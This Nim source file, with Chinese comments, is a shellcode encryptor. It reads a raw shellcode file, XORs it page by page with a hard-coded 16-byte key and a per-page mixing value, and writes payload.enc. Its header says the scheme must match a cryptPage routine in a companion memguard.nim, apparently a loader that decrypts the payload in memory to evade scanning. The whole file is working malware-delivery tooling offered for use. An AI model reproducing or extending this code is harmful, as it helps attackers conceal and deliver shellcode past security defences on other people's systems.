# ══════════════════════════════════════════════════════════════════════════
#  encrypt_tool.nim —— shellcode 加密器（生成 payload.enc）
#
#  算法必须与 memguard.nim 的 cryptPage 完全一致：
#    第 pageIdx 页、页内偏移 off 的字节，异或 (key[off & 15]
#        ^ (pageIdx*0x9E3779B1 >> 7) 的低两字节)
#  加密/解密同一函数（对称），缺一不可。
#
#  用法： ./encrypt_tool shellcode.bin payload.enc
# ══════════════════════════════════════════════════════════════════════════
import std/[os, strutils]

const
  KEY: array[16, byte] = [0x6E'u8,0xDB,0xC7,0x12,0xF9,0xFA,0x78,0x58,
                          0xCB,0xDE,0x42,0x10,0xE6,0x64,0x23,0xBD]
  PAGE = 4096'u32

proc streamByte(pageIdx, off: uint32): byte {.inline.} =
  let kk = KEY[off and 15]
  let mix = (pageIdx * 0x9E37_79B1'u32) shr 7
  kk xor byte(mix and 0xFF) xor byte((mix shr 8) and 0xFF)

proc crypt(buf: var seq[byte]) =
  var i = 0
  while i < buf.len:
    let pageIdx = uint32(i div int(PAGE))
    let off = uint32(i mod int(PAGE))
    buf[i] = buf[i] xor streamByte(pageIdx, off)
    inc i

when isMainModule:
  if paramCount() < 2:
    echo "用法: ", extractFilename(getAppFilename()), " <shellcode.bin> <payload.enc>"
    quit(1)
  let src = paramStr(1)
  let dst = paramStr(2)
  if not fileExists(src):
    echo "[!] 找不到 ", src
    quit(2)
  var data = cast[seq[byte]](readFile(src))
  echo "[1] 读入 ", data.len, " 字节"
  crypt(data)
  writeFile(dst, cast[string](data))
  echo "[2] 已写出 ", dst, "（", data.len, " 字节，key=16B 内置）"
  echo "[3] 页数 = ", (data.len + 4095) div 4096
